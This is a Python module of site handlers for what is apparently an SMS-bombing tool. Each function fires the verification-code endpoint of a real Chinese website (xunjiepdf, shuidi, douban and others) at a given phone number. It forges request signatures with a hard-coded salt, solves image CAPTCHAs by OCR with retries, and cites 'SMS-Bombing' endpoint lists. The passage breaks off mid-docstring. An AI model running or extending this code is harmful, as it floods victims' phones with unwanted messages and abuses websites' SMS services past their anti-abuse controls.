# -*- coding: utf-8 -*-
"""站点函数框架（原函数已于 2026-12-23 并入 site15.py，本文件只留框架）。

新增站点往这里加：签名 func(tab, browser, phone, dry_run=True)，
写好后把函数名加进文件末尾 FUNCTIONS，main.py 自动认。
- dry_run=True 只检查关键元素，不点发送
- 真实运行 tab.listen 抓发码接口响应，交给 common.judge_success 判定
"""
import json
import time

from common import logger, mask_phone


def _find(tab, *selectors, timeout=5):
    for sel in selectors:
        try:
            ele = tab.ele(sel, timeout=timeout)
        except Exception:
            ele = None
        if ele:
            return ele
    return None


def _click(tab, ele):
    try:
        ele.click()
    except Exception:
        try:
            ele.click(by_js=True)
        except Exception:
            pass


def _capture(tab, target, click_fn, name, phone, timeout=12):
    """点发送 -> 抓 target 响应 -> 返回响应体字符串（抓不到返回 None）。"""
    tab.listen.start(targets=target)
    try:
        click_fn()
        pkt = tab.listen.wait(timeout=timeout)
    except Exception as e:
        logger.info(f'{name}失败：点击/监听异常 {e}')
        return None
    finally:
        tab.listen.stop()
    if not pkt:
        logger.info(f'{name}失败：未抓到 {target} 响应')
        return None
    try:
        body = pkt.response.body
    except Exception as e:
        logger.info(f'{name}失败：响应体读取失败 {e}')
        return None
    logger.info(f'----{name}{mask_phone(phone)}----：{body}')
    return body


def xunjie(tab, browser, phone, dry_run=True):
    """157 迅捷办公（xunjiepdf.com）——传统注册页 + 自绘图形码 + 明文 JSON 发码接口（纯 HTTP）。

    2026-12-23 实测（随机号，已实际发出）：

    页面：https://www.xunjiepdf.com/login 注册表单（jQuery 传统页，非 SPA）
      input.js-register-tel 手机号 / .js-register-password 密码
      input.js-register-imgcode 图形码（img#register-imgcode）
      input.js-register-checkcode 短信码 / button.js-get-register-code 获取验证码

    接口（全部明文 JSON，签名 = md5(按 key 排序的 k=v&… + 固定盐)）：
      1) GET  /api/v4/getutctime                       -> {'code':10000,'utctime':<ts>}
      2) POST /api/v4/imgverify
           deviceid,softname=pdfconverter,softversion=1.0.0,timestamp=<utctime>,
           productid=134,datasign
         -> {'code':10000,'message':'data:image/jpg;base64,…'}   # 图形码图片
      3) POST /api/v4/smsverify
           + account=<手机号>, verifytype=register, imgcode=<图形码>
         -> {'code':10000,'message':'verify code already sent'}   # 发码成功
            19001/18006 = 图形码错（换图重试）
            10061 = 发送太频繁 / 19003 = 该账号已注册

    关键点：timestamp 必须用 /getutctime 返回的服务器时间，用本地时间会被判 10060。
    评分：B（普通英数图形码，ddddocr 一把过；纯 HTTP，不依赖浏览器）。
    """
    import base64
    import hashlib
    import random

    API = 'https://app.xunjiepdf.com/api/v4'
    SALT = 'hUuPd20171206LuOnD'
    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')

    def _sign(data):
        s = '&'.join('%s=%s' % (k, data[k]) for k in sorted(data)) + SALT
        return hashlib.md5(s.encode('utf-8')).hexdigest().lower()

    try:
        import requests
    except Exception as e:
        logger.info(f'xunjie失败：缺少 requests（{e}）')
        return None
    try:
        from site10 import _ocr_img
    except Exception as e:
        logger.info(f'xunjie失败：无法导入 OCR（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': UA, 'Referer': 'https://www.xunjiepdf.com/login'})

    deviceid = ''.join(random.choice('0123456789abcdef') for _ in range(32))
    ts = {'t': None}

    def _base():
        return {
            'deviceid': deviceid,
            'softname': 'pdfconverter',
            'softversion': '1.0.0',
            'timestamp': ts['t'] or int(time.time()),
            'productid': 134,
        }

    def _utc():
        try:
            r = s.get(API + '/getutctime', timeout=10)
            j = r.json()
            if j.get('code') == 10000:
                ts['t'] = j['utctime']
                return True
        except Exception as e:
            logger.info(f'xunjie取 UTC 时间失败：{e}')
        return False

    def _img():
        d = _base()
        d['datasign'] = _sign(d)
        try:
            r = s.post(API + '/imgverify', data=d, timeout=12)
            j = r.json()
        except Exception as e:
            logger.info(f'xunjie取图形码异常：{e}')
            return b''
        if j.get('code') != 10000:
            logger.info(f'xunjie取图形码失败：{str(j)[:120]}')
            return b''
        msg = j.get('message') or ''
        if ',' in msg:
            try:
                return base64.b64decode(msg.split(',', 1)[1])
            except Exception:
                return b''
        return b''

    if not _utc():
        # UTC 取不到就退回本地时间（部分环境仍可用）
        ts['t'] = int(time.time())
    raw = _img()
    code = _ocr_img(raw) if raw else ''
    logger.info(f'xunjie 图形码 OCR：{code!r}')
    if not code:
        logger.info('xunjie失败：图形码识别为空')
        return None
    if dry_run:
        logger.info('xunjie dry-run 通过（图形码可取且可识别）')
        return None

    for attempt in range(1, 6):
        if attempt > 1:
            raw = _img()
            code = _ocr_img(raw) if raw else ''
            logger.info(f'xunjie 换图后 OCR：{code!r}')
            if not code:
                continue
        d = _base()
        d.update({'account': phone, 'verifytype': 'register', 'imgcode': code})
        d['datasign'] = _sign(d)
        try:
            r = s.post(API + '/smsverify', data=d, timeout=12)
            body = r.text
        except Exception as e:
            logger.info(f'xunjie发码异常：{e}')
            return None
        logger.info(f'----xunjie{mask_phone(phone)}----：{body[:200]}')
        try:
            j = r.json()
        except Exception:
            j = {}
        c = j.get('code')
        if c == 10000:
            return body
        if c in (19001, 18006, 10060):
            continue          # 图形码不对 / 校验失败 -> 换图重试
        return None
    return None


def shuidi(tab, browser, phone, dry_run=True):
    """158 水滴信用（shuidi.cn）——传统服务端渲染注册页：手机号 + 密码 + 短信验证码。

    2026-12-24 实测（随机号）：
      https://shuidi.cn/regist（jQuery/zepto 传统页，非 SPA）
        #telphone 请输入手机号码 / #pwd 请输入密码(6~18位)
        #code 请输入验证码（name=check_code）
        input.get-code 「获取验证码」/ input[type=submit] 「注册」
      点「获取验证码」-> GET https://shuidi.cn/user
        ?action=get_verification_code&phone=<手机号>&type=10006
        -> {'status': 0, 'message': '请求成功!', 'data': []}    # 成功
           {'status': 1, 'message': '发送失败', 'data': []}      # 号码无效
      该接口纯 HTTP 就能复现：requests GET /regist 拿 cookie -> GET /user。

    评分：A（没有图形验证码，明文 JSON，纯 HTTP 可复现）。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'shuidi失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': UA, 'Referer': 'https://shuidi.cn/regist'})

    try:
        page = s.get('https://shuidi.cn/regist', timeout=15)
    except Exception as e:
        logger.info(f'shuidi失败：打开注册页异常 {e}')
        return None
    if page.status_code != 200 or '获取验证码' not in page.text:
        logger.info(f'shuidi失败：注册页异常 status={page.status_code}')
        return None
    if dry_run:
        logger.info('shuidi dry-run 通过（注册页有 手机号 + 密码 + 获取验证码）')
        return None

    try:
        r = s.get('https://shuidi.cn/user', params={
            'action': 'get_verification_code',
            'phone': phone,
            'type': 10006,
        }, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'shuidi失败：发码请求异常 {e}')
        return None

    logger.info(f'----shuidi{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('status') == 0:
        return body
    logger.info(f'shuidi失败：{j.get("message")}')
    return None


def solarbe(tab, browser, phone, dry_run=True):
    """159 索比光伏网（solarbe.com）——传统注册页：手机号 + 密码 + 短信验证码。

    2026-12-24 实测（随机号）：
      https://www.solarbe.com/register（传统表单，非 SPA）
        input[name=telNum] 请输入手机号码
        input[name=loginPwd] / input[name=confirmPwd] 密码
        input[name=verCode] 验证码
        button.registerGetCode onclick="getCode()" 「获取验证码」
      点获取验证码 -> POST https://www.solarbe.com/send/message   (form: mobile=<手机号>)
        <- {'code': 0, 'msg': 'success.'}      # 发码成功
      纯 HTTP 可复现：requests GET 注册页 -> POST /send/message，
      必须带 X-Requested-With: XMLHttpRequest + Referer + Accept 等浏览器头（否则 404）。

    评分：A（无图形验证码、明文 JSON、纯 HTTP）。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'solarbe失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': UA,
        'Referer': 'https://www.solarbe.com/register',
        'X-Requested-With': 'XMLHttpRequest',
        'Accept': 'application/json, text/javascript, */*; q=0.01',
        'Origin': 'https://www.solarbe.com',
    })

    try:
        page = s.get('https://www.solarbe.com/register', timeout=15)
    except Exception as e:
        logger.info(f'solarbe失败：打开注册页异常 {e}')
        return None
    if page.status_code != 200 or '获取验证码' not in page.text:
        logger.info(f'solarbe失败：注册页异常 status={page.status_code}')
        return None
    if dry_run:
        logger.info('solarbe dry-run 通过（注册页有 手机号 + 验证码 + 获取验证码）')
        return None

    try:
        r = s.post('https://www.solarbe.com/send/message',
                   data={'mobile': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'solarbe失败：发码请求异常 {e}')
        return None

    logger.info(f'----solarbe{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 0:
        return body
    logger.info(f'solarbe失败：{j.get("msg")}')
    return None


def chem17(tab, browser, phone, dry_run=True):
    """160 化工仪器网（chem17.com）——首页「快速发布询价」弹窗：手机号 + 短信验证码。

    2026-12-24 实测（随机号，已经实际发码）：
      首页 https://www.chem17.com/ 的弹窗 #popupXunJia：
        #phone / #code / a#zcHQ onclick="getmobilecode()" 「获取验证码」
        弹窗里还有 #proName 仪器名称、#companyName 公司全称、#peopleName 联系人
      getmobilecode() -> CommonFunc.SendMobileValidLoginNoDrag2026(phone, '') ：
        POST https://www.chem17.com/ajax/MTnets.UserManage.Common.CommonFunc,UserManage2013_Common.ashx
             ?_method=SendMobileValidLoginNoDrag2026&_session=rw
           body: 'mobile=<手机号>\r\nclientId='      （Content-Type: application/x-www-form-urlencoded）
        <- "'1'"    成功（页面 JS 里 GetmobileCode != 1 才报错）
           "'-10'"  请输入11位手机号！
           "'-11'"  短信发送时间间隔不能少于1分钟！
           "'-12'"  该手机号不存在！
           "'-2'"   当天发送验证码次数过多
           "'-1'"   发送验证码失败
      该接口不需要图形验证码（JS 注释：获取验证码, 不需要图片验证码），纯 HTTP 可复现。

    评分：A（无图形验证码，纯 HTTP，明文返回）。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'chem17失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36')
    URL = ('https://www.chem17.com/ajax/MTnets.UserManage.Common.CommonFunc,'
           'UserManage2013_Common.ashx?_method=SendMobileValidLoginNoDrag2026&_session=rw')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': UA,
        'Referer': 'https://www.chem17.com/',
        'Origin': 'https://www.chem17.com',
        'X-Requested-With': 'XMLHttpRequest',
    })

    try:
        page = s.get('https://www.chem17.com/', timeout=20)
    except Exception as e:
        logger.info(f'chem17失败：打开首页异常 {e}')
        return None
    if page.status_code != 200 or 'getmobilecode' not in page.text:
        logger.info(f'chem17失败：首页异常 status={page.status_code}')
        return None
    if dry_run:
        logger.info('chem17 dry-run 通过（首页有 手机号 + 获取验证码 getmobilecode）')
        return None

    try:
        r = s.post(URL, data='mobile=' + phone + '\r\nclientId=', timeout=15,
                   headers={'Content-Type': 'application/x-www-form-urlencoded'})
        body = r.text
    except Exception as e:
        logger.info(f'chem17失败：发码请求异常 {e}')
        return None

    logger.info(f'----chem17{mask_phone(phone)}----：{body[:200]}')
    code = body.strip().strip("'\"")
    if code == '1':
        return body
    logger.info(f'chem17失败：返回 {code}')
    return None


def yolanda(tab, browser, phone, dry_run=True):
    """162 yolanda（ttq.api.yolanda.hk 的 identifying_code 接口）——来自 GitHub GETAPI.json 端点清单反查。

    2026-12-24 实测（随机号 + 非法号 12345 双测）：
      GET http://ttq.api.yolanda.hk/api/v5/users/identifying_code.json
          ?address=&app_id=TTQ&app_revision=2.2.2&cellphone_type=iPhone%206s-12.4
          &login=<手机号>&mob_type=1&platform=iphone&send_type=1&systemLaunguage=zh-Hans-CN
        -> {"status":{"code":"20000","no":"<uuid>"}}                 # 成功
        非法号 12345 -> {"status":{"code":"50000","message":"无效的手机号码或邮箱，请重新输入！"}}
        （20000 与 50000 有区分，不是假成功；无图形验证码，纯 HTTP GET）

    成功判定：status.code == "20000"。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'yolanda失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
    URL = ('http://ttq.api.yolanda.hk/api/v5/users/identifying_code.json'
           '?address=&app_id=TTQ&app_revision=2.2.2&cellphone_type=iPhone%206s-12.4'
           '&login={phone}&mob_type=1&platform=iphone&send_type=1'
           '&systemLaunguage=zh-Hans-CN')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': UA})

    if dry_run:
        try:
            r = s.get('http://ttq.api.yolanda.hk/', timeout=10)
            logger.info(f'yolanda dry-run 通过（接口连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'yolanda dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.get(URL.format(phone=phone), timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'yolanda失败：请求异常 {e}')
        return None

    logger.info(f'----yolanda{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    st = j.get('status') or {}
    if str(st.get('code')) == '20000':
        return body
    logger.info(f'yolanda失败：{st.get("message") or st.get("code")}')
    return None


def eheren(tab, browser, phone, dry_run=True):
    """163 eheren（auth.eheren.com 注册发码接口）——来自 GitHub 520Qiuyu/smsBoom
    sms-test-tool 端点模块清单（155 条，2026-12 抓取）的明文发码接口。

    2026-12-24 实测（随机号 + 非法号 12345 双测）：
      POST https://auth.eheren.com/service-authentication/register/sendVerificationCode
        form: cellPhoneNum=<手机号>&sysCode=1001048&type=6&token=
        必带头：phsSign: Wg/l8rLswdfvSjaSELHimb9PwuSvQuff
                Origin: https://h5.eheren.com / Referer: https://h5.eheren.com/yixing_pc/
                X-Requested-With: mark.via.gp / Accept: application/json
        -> {'code':'1','message':'成功','respCode':'999001','errorCode':None,'result':True}
        非法号 12345 -> {'code':'0','message':'12345短信发送失败','respCode':'0','result':None}
        （成功/失败有区分；无图形验证码，纯 HTTP）

    成功判定：code == '1' 且 result is True。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'eheren失败：缺少 requests（{e}）')
        return None

    URL = 'https://auth.eheren.com/service-authentication/register/sendVerificationCode'
    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) '
          'Chrome/116.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) '
          'NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x6309062b) '
          'XWEB/9079')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': UA,
        'Accept': 'application/json',
        'Content-Type': 'application/x-www-form-urlencoded;charset=UTF-8',
        'Origin': 'https://h5.eheren.com',
        'Referer': 'https://h5.eheren.com/yixing_pc/',
        'X-Requested-With': 'mark.via.gp',
        'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7',
        'phsSign': 'Wg/l8rLswdfvSjaSELHimb9PwuSvQuff',
    })

    if dry_run:
        try:
            r = s.get('https://h5.eheren.com/', timeout=10)
            logger.info(f'eheren dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'eheren dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post(URL, data={
            'cellPhoneNum': phone, 'sysCode': '1001048', 'type': '6', 'token': '',
        }, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'eheren失败：请求异常 {e}')
        return None

    logger.info(f'----eheren{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if str(j.get('code')) == '1' and j.get('result') is True:
        return body
    logger.info(f'eheren失败：{j.get("message") or j.get("code")}')
    return None


def eqxiu(tab, browser, phone, dry_run=True):
    """165 易企秀（passport.eqxiu.com 手机验证码）——来自 GitHub 端点清单
    （GETAPI.json 第 905 条 / hirgen SMSBoomHtml js/api.js 第 205 条），
    上轮随机号 + 非法号双测通过、因命中即停未提交，本轮启用。

    2026-12-24 实测：
      GET https://passport.eqxiu.com/eqs/sms/token?phone=<手机号>
        -> {"success":true,"code":200,"msg":"操作成功","obj":"<32位hash>",...}
        非法号 12345 -> {"success":false,"code":110007,"msg":"手机号码格式不合法",...}
      带 type=quickLogin&checkPhone=1&channel=21&version=4.4.1 的写法同样成功。
      无图形验证码，纯 HTTP GET。

    成功判定：success is True 且 code == 200。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'eqxiu失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
    URL = 'https://passport.eqxiu.com/eqs/sms/token'
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': UA})

    if dry_run:
        try:
            r = s.get('https://www.eqxiu.com/', timeout=10)
            logger.info(f'eqxiu dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'eqxiu dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.get(URL, params={'phone': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'eqxiu失败：请求异常 {e}')
        return None

    logger.info(f'----eqxiu{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('success') is True and str(j.get('code')) == '200':
        return body
    logger.info(f'eqxiu失败：{j.get("msg") or j.get("code")}')
    return None


def acadsoc(tab, browser, phone, dry_run=True):
    """166 阿卡索（acadsoc.com.cn）——来自 GitHub uernamezzj/SMS-Bombing 的「短信通道实收审计」
    仓库 sources.json / plugins.py（2026-12-06 实收审计：acadsoc 的 B2B_SendSmsCode 走独立通道，REAL）。

    2026-12-24 实测（随机号 + 非法号 12345 双测）：
      POST https://www.acadsoc.com.cn/Ajax/Web.UI.Fun.User.aspx?method=B2B_SendSmsCode
        form: phone=<手机号>
        头: Content-Type: application/x-www-form-urlencoded
            Referer: https://www.acadsoc.com.cn/register
            Origin: https://www.acadsoc.com.cn
        -> {"code":0,"msg":null,"value":{"code":"0","msg":""}}           # 成功
        非法号 12345 -> {"code":0,"msg":null,"value":{"code":"-11","msg":"手机号码的格式不正确。"}}
        （顶层 code 都是 0，要看 value.code == "0" 才算成功；无图形码，纯 HTTP POST）

    成功判定：value.code == "0"。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'acadsoc失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
    URL = 'https://www.acadsoc.com.cn/Ajax/Web.UI.Fun.User.aspx?method=B2B_SendSmsCode'
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': UA,
        'Content-Type': 'application/x-www-form-urlencoded',
        'Referer': 'https://www.acadsoc.com.cn/register',
        'Origin': 'https://www.acadsoc.com.cn',
    })

    if dry_run:
        try:
            r = s.get('https://www.acadsoc.com.cn/', timeout=10)
            logger.info(f'acadsoc dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'acadsoc dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post(URL, data={'phone': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'acadsoc失败：请求异常 {e}')
        return None

    logger.info(f'----acadsoc{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    v = j.get('value') or {}
    if str(v.get('code')) == '0':
        return body
    logger.info(f'acadsoc失败：{v.get("msg") or v.get("code")}')
    return None


def draw(tab, browser, phone, dry_run=True):
    """167 画啦啦（61draw.com）——来自 GitHub uernamezzj/SMS-Bombing 的
    「短信通道实收审计」sources.json / plugins.py（2026-12-06 审计，状态 REAL）。

    2026-12-24 实测（随机号 + 非法号 12345 双测）：
      POST https://gw-sp.61info.cn/bizcenter-usercenter/o/login/sendCaptcha
        JSON: {"mobile": "<手机号>", "telCode": "86"}
        头: Content-Type: application/json;charset=UTF-8
            Referer: https://www.61draw.com/
            Origin: https://gw-sp.61info.cn
            lang: zh-Hans
        -> {"code":0,"msg":"OK","succeed":true}                  # 成功（首条免码）
        非法号 12345 -> {"code":4003,"msg":"請重新核對手機號及區號選擇是否有誤","succeed":false}
        注意：审计仓库写的 telCode 是 "1"，现在要写区号 "86"（写 "1" 会回 4003）；
              同号重复请求 -> {"code":101,"msg":"服務器開小差了，請重試"}（换新号即可）。
              审计注：同号首条免码，第 2 条起回 4011 要图形码。

    成功判定：code == 0 且 succeed is True。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'draw失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
    URL = 'https://gw-sp.61info.cn/bizcenter-usercenter/o/login/sendCaptcha'
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': UA,
        'Content-Type': 'application/json;charset=UTF-8',
        'Referer': 'https://www.61draw.com/',
        'Origin': 'https://gw-sp.61info.cn',
        'lang': 'zh-Hans',
    })

    if dry_run:
        try:
            r = s.get('https://www.61draw.com/', timeout=10)
            logger.info(f'draw dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'draw dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post(URL, json={'mobile': phone, 'telCode': '86'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'draw失败：请求异常 {e}')
        return None

    logger.info(f'----draw{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if str(j.get('code')) == '0' and j.get('succeed') is True:
        return body
    logger.info(f'draw失败：{j.get("msg") or j.get("code")}')
    return None


def douban(tab, browser, phone, dry_run=True):
    """168 豆瓣（accounts.douban.com）——手机号登录/注册发码，来自 GitHub
    uernamezzj/SMS-Bombing「短信通道实收审计」plugins.py 的 douban handler（审计 REAL）。

    2026-12-24 实测流程：
      1) POST https://accounts.douban.com/j/mobile/login/request_phone_code
         form: area_code=+86 & number=<手机号> & analytics=analytics_log
         -> {"status":"failed","message":"captcha_required",
             "payload":{"captcha_id":"phone:captcha:<hex>",
                        "captcha_image_url":"https://accounts.douban.com/j/captcha/show?vid=...&size=small"}}
      2) GET captcha_image_url（带会话 cookie，Referer accounts.douban.com）→ 6 位字符图 → ddddocr ≥
      3) 再 POST 同一接口，加 captcha_id + captcha_solution → {"status":"success","message":"success"}
         识别错 -> "图形验证码输入错误" + 新 captcha_id，换图重打（实测第 3 次成功）

    成功判定：status == 'success'。无第三方滑块，只有普通字符图形码（OCR 可过）。
    """
    try:
        import json as _json
        import re
        import requests
    except Exception as e:
        logger.info(f'douban失败：缺少 requests（{e}）')
        return None
    try:
        from site10 import _ocr_img
    except Exception as e:
        logger.info(f'douban失败：无法导入 OCR（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
    API = 'https://accounts.douban.com/j/mobile/login/request_phone_code'
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': UA,
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'Referer': 'https://accounts.douban.com/passport/login',
        'Origin': 'https://accounts.douban.com',
        'X-Requested-With': 'XMLHttpRequest',
    })

    def base():
        return {'area_code': '+86', 'number': phone, 'analytics': 'analytics_log'}

    def fetch_captcha():
        try:
            r = s.post(API, data=base(), timeout=15)
            d = r.json()
        except Exception as e:
            logger.info(f'douban取图码异常：{e}')
            return None, None
        if d.get('status') == 'success':
            return {'already': True}, r.text
        p = d.get('payload') or {}
        if not (p.get('captcha_id') and p.get('captcha_image_url')):
            logger.info(f'douban取图码失败：{r.text[:160]}')
            return None, None
        try:
            img = s.get(p['captcha_image_url'],
                        headers={'Referer': 'https://accounts.douban.com/'}, timeout=15).content
            ans = re.sub(r'[^0-9A-Za-z]', '', _ocr_img(img))
        except Exception as e:
            logger.info(f'douban取图/OCR 异常：{e}')
            return None, None
        logger.info(f'douban 图形码 OCR：{ans!r}（len={len(ans)}）')
        return {'id': p['captcha_id'], 'ans': ans}, r.text

    cap, _ = fetch_captcha()
    if not cap:
        return None
    if dry_run:
        logger.info('douban dry-run 通过（取到图形码并可 OCR）')
        return None
    if cap.get('already'):
        logger.info('douban 无需图形码直接成功')
        return '{"status":"success"}'

    for i in range(1, 9):
        if not cap.get('ans'):
            logger.info(f'douban 第{i}轮 OCR 为空，换图')
            cap, _ = fetch_captcha()
            if cap and cap.get('already'):
                return '{"status":"success"}'
            continue
        data = base()
        data['captcha_id'] = cap['id']
        data['captcha_solution'] = cap['ans']
        try:
            r = s.post(API, data=data, timeout=15)
            body = r.text
            d = r.json()
        except Exception as e:
            logger.info(f'douban提交异常：{e}')
            return None
        logger.info(f'----douban{mask_phone(phone)}----：{body[:200]}')
        if d.get('status') == 'success':
            return body
        msg = str(d.get('message', '')) + str(d.get('description', ''))
        if 'captcha' in msg or '验证码' in msg:
            cap, _ = fetch_captcha()
            if cap and cap.get('already'):
                return '{"status":"success"}'
            continue
        logger.info(f'douban失败：{msg[:100]}')
        return None
    logger.info('douban失败：图形码 8 次未过')
    return None


def henhuo(tab, browser, phone, dry_run=True):
    """169 很火（henhuoapp.com）——来自 GitHub uernamezzj/SMS-Bombing
    「短信通道实收审计」plugins.py 的 henhuo handler（审计 REAL）。

    2026-12-24 实测流程：
      1) GET http://www.henhuoapp.com/api/method/imgCode?phone=<手机号>&r=<rand>
         -> PNG 4 位数字图（验证码按号码绑定，必须带 phone）→ ddddocr
      2) GET http://www.henhuoapp.com/api/method/getCode?phone=<手机号>&imgcode=<4位>&type=1
         -> {"code":"1","data":[],"message":"成功"}                   # 成功
         非法号 12345 -> {"code":"0003","data":[],"message":"手机号码错误，不是手机号码"}
         识别错 -> 含 "2004" / 验证码错误 → 换图再打（最多 6 轮）

    成功判定：code == "1"。
    """
    try:
        import json as _json
        import random
        import re
        import time

        import requests
    except Exception as e:
        logger.info(f'henhuo失败：缺少 requests（{e}）')
        return None
    try:
        from site10 import _ocr_img
    except Exception as e:
        logger.info(f'henhuo失败：无法导入 OCR（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
    base = 'http://www.henhuoapp.com/api/method/'
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': UA, 'Referer': 'http://www.henhuoapp.com/'})

    def get_img():
        try:
            r = s.get(base + 'imgCode', params={'phone': phone, 'r': random.randint(1, 999999)}, timeout=15)
        except Exception as e:
            logger.info(f'henhuo取图异常：{e}')
            return ''
        if not r.content.startswith(b'\x89PNG'):
            logger.info(f'henhuo取图非 PNG：{r.status_code} {r.text[:120]}')
            return ''
        ans = re.sub(r'[^0-9A-Za-z]', '', _ocr_img(r.content))
        logger.info(f'henhuo 图形码 OCR：{ans!r}（len={len(ans)}）')
        return ans

    if dry_run:
        ans = get_img()
        if ans:
            logger.info('henhuo dry-run 通过（取到图形码并可 OCR）')
        return None

    for i in range(1, 7):
        ans = get_img()
        if not ans:
            time.sleep(0.6)
            continue
        try:
            r = s.get(base + 'getCode', params={'phone': phone, 'imgcode': ans, 'type': '1'}, timeout=15)
            body = r.text
        except Exception as e:
            logger.info(f'henhuo发码异常：{e}')
            return None
        logger.info(f'----henhuo{mask_phone(phone)}----：{body[:200]}')
        try:
            j = r.json()
        except Exception:
            j = {}
        if str(j.get('code')) == '1':
            return body
        msg = str(j.get('message') or body[:100])
        if '2004' in body or '验证码错误' in msg or '图片验证码' in msg:
            logger.info(f'henhuo 第{i}轮图形码错误，换图')
            time.sleep(0.8)
            continue
        logger.info(f'henhuo失败：{msg[:120]}')
        return None
    logger.info('henhuo失败：图形码 6 轮未过')
    return None


def hujiang(tab, browser, phone, dry_run=True):
    """170 沪江（pass.hujiang.com）——来自 GitHub uernamezzj/SMS-Bombing
    「短信通道实收审计」plugins.py 的 hujiang handler（审计 REAL）。

    2026-12-24 实测流程：
      1) GET https://captcha.yeshj.com/api_v2?w=200&h=96&t=<ms>
         -> var HJCaptcha = {"img":"//captcha.yeshj.com/image?token=...&w=200&h=96",
                             "token":"<token>"};
      2) GET 图片（PNG）→ PIL 灰度放大 3 倍 → ddddocr
         图可能是 4 位字符（如 kaC4）或算式（如 8+12=?），都要处理：
         有运算符就求值，否则取字母数字前 4 位。
      3) POST https://pass.hujiang.com/Handler/UCenter.json?action=SendMsg
         form: mobile=+86-<手机号>&imgcode=<答案>&token=<token>
